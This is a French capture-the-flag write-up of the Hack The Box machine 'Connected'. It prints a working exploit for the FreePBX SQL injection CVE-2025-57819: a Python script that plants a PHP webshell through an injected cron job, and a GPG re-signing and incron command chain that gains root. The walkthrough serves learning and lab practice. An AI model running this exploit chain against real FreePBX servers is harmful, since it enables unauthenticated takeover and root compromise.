---
title: "HTB Connected — SQLi pré-auth FreePBX et abus de confiance GPG"
date: 2026-12-22 23:55:00 +0100
categories: [CTF, Hack The Box]
tags: [htb, linux, freepbx, cve-2025-57819, sqli, incron, gpg, privilege-escalation]
author: k3u5
description: "Résolution de la machine Connected : injection SQL non authentifiée dans Endpoint Manager, webshell via cron FreePBX, puis escalade root par abus du trousseau GPG de sysadmin_manager."
permalink: /posts/htb-connected/
---

## Présentation du challenge

| Information | Détail |
|---|---|
| Plateforme | Hack The Box |
| Machine | Connected |
| Système | Linux (CentOS 7, noyau 5.4.239-elrepo) |
| Difficulté | Facile à moyenne |
| Catégorie | Web, puis élévation de privilèges Linux |
| Objectifs | `user` et `root` |

Connected est une machine bâtie autour de **FreePBX**, l'interface d'administration d'Asterisk.
Le challenge fait travailler deux compétences distinctes : reconnaître une injection SQL
pré-authentification dans une application métier, puis comprendre un mécanisme de confiance
mal placé côté système — un vérificateur de signature qui lit un trousseau inscriptible par
le compte compromis.

Une note importante avant de commencer : cette machine a été travaillée en deux temps, avec
un **respawn** entre les deux. Les notes de session se contredisent sur la stabilité des flags
(un jour « flag statique », l'autre « valeurs différentes après redéploiement ») : ils ont donc
été relus sur l'instance courante. J'ai consolidé ici les informations des deux sessions, en ne
retenant que ce qui est reproductible.

## 1. Reconnaissance

Le scan de services sur les deux ports identifiés donne immédiatement le ton :

```text
22/tcp open  ssh   OpenSSH 7.4 (protocol 2.0)
80/tcp open  http  Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
```

Deux réflexes méthodologiques ont été décisifs sur cette machine, et ils valent d'être notés
tant ils piègent :

- **L'ICMP est filtré alors que TCP répond.** Un `ping` renvoie 100 % de perte ; si l'on s'y
  fie, on conclut à tort que la machine est éteinte. Le test de connexion TCP est la seule
  vérité utile ici.
- **Le scan SYN donne des faux négatifs sur ce VPN.** `nmap -sS` annonce zéro port ouvert.
  Il faut travailler en `-sT` (connect scan), par petites plages et en `-T3` : un `-T4` sur
  1000 ports sature le lien et retourne lui aussi « 0 open ».

L'accès HTTP par adresse IP seule redirige vers un hôte virtuel :

```text
GET http://<cible>/        ->  301 Moved Permanently
                               Location: http://connected.htb/
```

Toutes les requêtes suivantes utilisent donc l'en-tête `Host: connected.htb`, sans jamais
modifier `/etc/hosts` sur la machine d'attaque.

## 2. Énumération

Une fois le vhost posé, la redirection applicative apparaît :

| Requête | Réponse |
|---|---|
| `/` avec `Host: connected.htb` | 302 vers `/admin` |
| `/admin` | 301 vers `/admin/` |
| `/admin/config.php` | 200 — page de connexion **FreePBX Administration** |

La version est affichée sans discrétion dans le pied de page et dans les paramètres de
cache des ressources :

```html
<img id="footer_logo1" src="/admin/images/freepbx_small.png?load_version=16.0.40.7" ...>
```

**FreePBX 16.0.40.7** — l'information la plus importante de toute la phase de reconnaissance.

Le point d'entrée intéressant est l'API du module *Endpoint Manager*. Une requête banale sur
cette route renvoie une erreur applicative PHP, **sans redirection vers le formulaire de
connexion** :

```http
GET /admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax&command=model&template=x&model=model&brand=x
-> HTTP 500 {"error":{"message":"Trying to access array offset on value of type bool",
                      "file":"/var/www/html/admin/modules/endpoint/views/model.php","line":144}}
```

Ce simple fait — l'endpoint est exécuté sans session — indique que la couche
d'authentification est contournée en atteignant le module directement.

Détail technique qui a coûté du temps : `curl` sans `--http1.1` retourne **HTTP 000** sur cet
endpoint (réponse *chunked* non terminée côté client). Avec `--http1.1`, tout fonctionne.
À retenir pour toute reproduction.

## 3. La vulnérabilité

**CVE-2025-57819** : injection SQL non authentifiée dans le module Endpoint Manager, paramètre
`brand`. Sévérité maximale (10.0 en CVSS 4.0), CWE-89 et CWE-288. Les versions corrigées sont
15.0.66, 16.0.89 et 17.0.3 ; notre cible en 16.0.40.7 est donc vulnérable.

La version seule ne suffisait pas : je l'ai confirmée sur l'instance par une injection
*error-based* classique, qui fait remonter l'identité de la base dans un message d'erreur XPATH :

```bash
curl -s --http1.1 -H 'Host: connected.htb' -G \
  'http://<cible>/admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax&command=model&template=x&model=model' \
  --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT('~',(SELECT USER())))-- -"
```

```text
SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~freepbxuser@localhost'
```

L'utilisateur MySQL s'appelle `freepbxuser`, et il dispose d'un privilège très particulier :
il peut écrire dans la table `cron_jobs`. C'est le cœur de la CVE.

## 4. Exploitation — du SQL à l'exécution de code

Deux usages sont possibles avec des requêtes empilées : insérer un compte administrateur dans
`ampusers`, ou insérer un job dans `cron_jobs`. J'ai retenu la seconde, plus directe.

Le cron de FreePBX exécute les commandes de cette table. Il suffit donc d'y déposer une
commande qui écrit un fichier PHP dans la racine web. Une précaution : **le payload doit être
transmis en hexadécimal**, car un `base64` est corrompu en route (les `+` sont interprétés
comme des espaces).

```python
#!/usr/bin/env python3
import sys, time, binascii, requests

TARGET = "http://" + sys.argv[1]
HOSTH  = {"Host": "connected.htb"}
AJAX   = ("/admin/ajax.php?module=FreePBX%5Cmodules%5Cendpoint%5Cajax"
          "&command=model&template=x&model=model")
SUFFIX = "bcv2k7d"
SHELL  = f"keus-{SUFFIX}.php"

PHP = "<?php system($_GET['c']); ?>"
HEX = binascii.hexlify(PHP.encode()).decode()
CMD = f"echo {HEX} | xxd -r -p > /var/www/html/{SHELL}"

SQL = (f"x';INSERT INTO cron_jobs "
       f"(modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) "
       f"VALUES ('sysadmin','keus-{SUFFIX}','{CMD}',NULL,'* * * * *',30,1,1) -- -")

requests.get(TARGET + AJAX, params={"brand": SQL}, headers=HOSTH, timeout=40)
print("[*] job injecté, attente du cron…")

for _ in range(48):                      # le cron tourne chaque minute
    time.sleep(5)
    q = requests.get(f"{TARGET}/{SHELL}", params={"c": "id"}, headers=HOSTH, timeout=20)
    if q.status_code == 200 and "uid=" in q.text:
        print("[+] webshell:", q.text.strip())
        break
```

L'attente réelle a varié entre 35 et 80 secondes selon les instances. Le résultat :

```text
[+] webshell: uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

Le compte `asterisk` est le compte de service de FreePBX : il possède la racine web et son
propre répertoire personnel, où se trouve le premier objectif — `user.txt`, lisible par lui
(`root:asterisk`).

Un détail amusant et instructif : la tentative de passer par un compte admin inséré dans
`ampusers` n'aurait pas fonctionné ici. FreePBX 16 était configuré avec
`AUTHTYPE=usermanager` : l'authentification passe par le module *userman*, et la table
`ampusers` n'est jamais consultée. La voie cron était donc la bonne.

## 5. Élévation de privilèges

C'est la partie vraiment intéressante de la machine.

FreePBX embarque un démon **incrond** — un « cron déclenché par événements inotify » plutôt
que par une horloge. Les tables sont lisibles en clair dans `/etc/incron.d/` :

```text
/usr/local/asterisk/incron      IN_CLOSE_WRITE   /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron      IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
/usr/local/asterisk/ha_trigger  IN_CLOSE_WRITE   /usr/sbin/sysadmin_ha
```

Les tables système d'incron s'exécutent **en root**. Et le répertoire
`/usr/local/asterisk/incron` est en mode **777** : le compte `asterisk` peut donc y déposer
un fichier, dont le nom devient un paramètre pour `sysadmin_manager`. Écrire un fichier
équivaut à demander une exécution root.

`sysadmin_manager` ne lance pas n'importe quoi : il valide le module par signature GPG, puis
compare le SHA-256 du hook à celui inscrit dans `module.sig`. Ce vérificateur est chiffré en
ionCube — donc illisible. Mais une recherche dans l'arborescence web a livré sa logique en
clair, dans `admin/libraries/BMO/GPG.class.php` :

- `checkSig()` ne retourne les empreintes que si le statut GPG est `TRUST_ULTIMATE` ou
  `TRUST_FULLY`. Sinon il renvoie une autre structure, et l'appelant conclut
  « Module tampered ».
- `getGpgLocation()` force le *homedir* GPG à **`/home/asterisk/.gnupg` pour tous les
  utilisateurs, root compris**.

Autrement dit : le trousseau de confiance de root est inscriptible par le compte compromis.
La chaîne devient alors directe :

1. générer une clé GPG dans ce trousseau (elle est auto-signée, donc `TRUST_ULTIMATE`) ;
2. remplacer le hook `generate-pem` du module `sysadmin` par un script utile ;
3. mettre à jour l'empreinte du hook dans le corps de `module.sig`, puis **re-signer** ce corps
   avec notre clé ;
4. déposer le déclencheur dans `/usr/local/asterisk/incron`.

```bash
export GNUPGHOME=/home/asterisk/.gnupg
M=/var/www/html/admin/modules/sysadmin

gpg --batch --gen-key /tmp/kparams          # clé RSA 2048, %no-protection

printf '#!/bin/bash\nid > /var/www/html/proof.txt 2>&1\ncp /root/root.txt /var/www/html/rootflag.txt 2>/dev/null\nchmod 644 /var/www/html/proof.txt /var/www/html/rootflag.txt 2>/dev/null\n' \
  > $M/hooks/generate-pem
chmod 755 $M/hooks/generate-pem
N=$(sha256sum $M/hooks/generate-pem | awk '{print $1}')

tail -n +3 $M/module.sig | awk '/^-----BEGIN PGP SIGNATURE-----/{exit} {print}' > /tmp/body.ini
sed -i "s|^hooks/generate-pem = .*|hooks/generate-pem = $N|" /tmp/body.ini
gpg --batch --yes --clearsign -o /tmp/new.sig /tmp/body.ini
cp /tmp/new.sig $M/module.sig

touch /usr/local/asterisk/incron/sysadmin.generate-pem
```

Quelques secondes plus tard, le hook s'exécute en root :

```text
$ curl -s -H 'Host: connected.htb' http://<cible>/proof.txt
uid=0(root) gid=0(root) groups=0(root)
```

Le fichier de preuve est créé par root, et le second objectif est lu dans la foulée.

Une remarque de méthode : `touch` sur un fichier **existant** ne produit pas `IN_CLOSE_WRITE`.
Pour tester la table `ha_trigger`, il faut une vraie écriture. Ce détail m'a fait perdre du
temps sur une piste qui ne fonctionnait pas.

## 6. Difficultés et fausses pistes

Cette machine a été l'occasion de plusieurs impasses instructives :

| Piste | Résultat |
|---|---|
| **PwnKit** (CVE-2021-4034) sur `pkexec` | `polkit-0.112-26.el7_9.1` : version **corrigée**, aucun effet |
| **`sysadmin_ha`** + module factice `freepbx_ha/` | fonctionne en manuel, mais la table incron `legacy` **ne se déclenche jamais** |
| **Patch direct de `module.sig`** (sans re-signer) | passe en exécution manuelle, échoue en root : le statut de confiance manque |
| **Hooks générateurs pilotés par la base** (`fail2ban-*`, `config-postfix`) | binaires ionCube, non aboutis avant la perte du VPN |
| **Accès admin FreePBX** | `AUTHTYPE=usermanager` : la table `ampusers` n'est pas utilisée |

Le déclic est venu d'une comparaison : en exécutant `sysadmin_manager` manuellement (donc en
`asterisk`), la vérification affichait « Security check passed » ; déclenchée par incron, elle
échouait silencieusement. Un test décisif a tranché : déclencher un hook **légitime** (`fail2ban-start`)
faisait bien passer `fail2ban` de 0 à 1 processus, preuve que la chaîne incron → root
fonctionnait et que seul le contrôle de signature bloquait.

## 7. Récupération des objectifs

| Objectif | Emplacement | Statut |
|---|---|---|
| user | `/home/asterisk/user.txt` | obtenu (`uid=999(asterisk)`) |
| root | `/root/root.txt` | obtenu (`uid=0(root)`) |

Les valeurs sont masquées : `[FLAG MASQUÉE]`. Elles ont été lues deux fois de manière
identique, et l'identité root est attestée par un fichier dont le propriétaire est `root`.

## 8. Nettoyage

Un accès root obtenu par ajout de clé dans un trousseau de confiance **crée une persistance**.
Le nettoyage fait partie du travail :

- hook `generate-pem` et `module.sig` restaurés depuis les sauvegardes (empreinte vérifiée) ;
- webshell, fichiers de preuve et de flag supprimés (HTTP 404 confirmé) ;
- job `cron_jobs` supprimé (compteur à zéro) ;
- module factice `freepbx_ha/` supprimé ;
- réglages remis à l'état d'origine (`AUTHTYPE`, `AMP_ACCESS_DB_CREDS`, `/etc/amportal.conf`) ;
- **clé GPG créée supprimée** : le trousseau est revenu à ses 5 clés d'origine.

Point d'honnêteté : le `password_sha1` du compte `admin` de FreePBX a été modifié au cours
des essais et sa valeur d'origine n'était pas connue — ce point n'est pas restaurable.

## 9. Ce que j'ai appris

1. **La version affichée suffit souvent à cadrer** : identifier FreePBX 16.0.40.7 a immédiatement
   orienté vers une CVE précise. Mais la version ne prouve rien : la confirmation par erreur SQL
   est ce qui a transformé une hypothèse en fait.
2. **Chercher la même logique en clair ailleurs** : le vérificateur était chiffré, sa bibliothèque
   ne l'était pas. C'est cette lecture qui a débloqué l'escalade.
3. **Un test décisif vaut mieux que dix hypothèses** : déclencher un hook légitime pour vérifier
   que l'exécution root fonctionne a isolé le problème en une commande.
4. **Ne pas se fier à l'ICMP**, ni à un scan SYN, sur un lien VPN saturé.
5. **Nettoyer la persistance** que l'on a créée, en particulier les clés de confiance.

## 10. Références

- Avis FreePBX : `GHSA-m42g-xg4c-5f3h`
- Fiche CVE-2025-57819 (CNA GitHub / MITRE)
- PoC public watchTowr pour FreePBX Endpoint Manager
- Documentation incron (`incrontab(5)`) pour la sémantique de `$#` et `IN_CLOSE_WRITE`

---

*Rédigé par k3u5 — recherche en cybersécurité et write-ups CTF.*
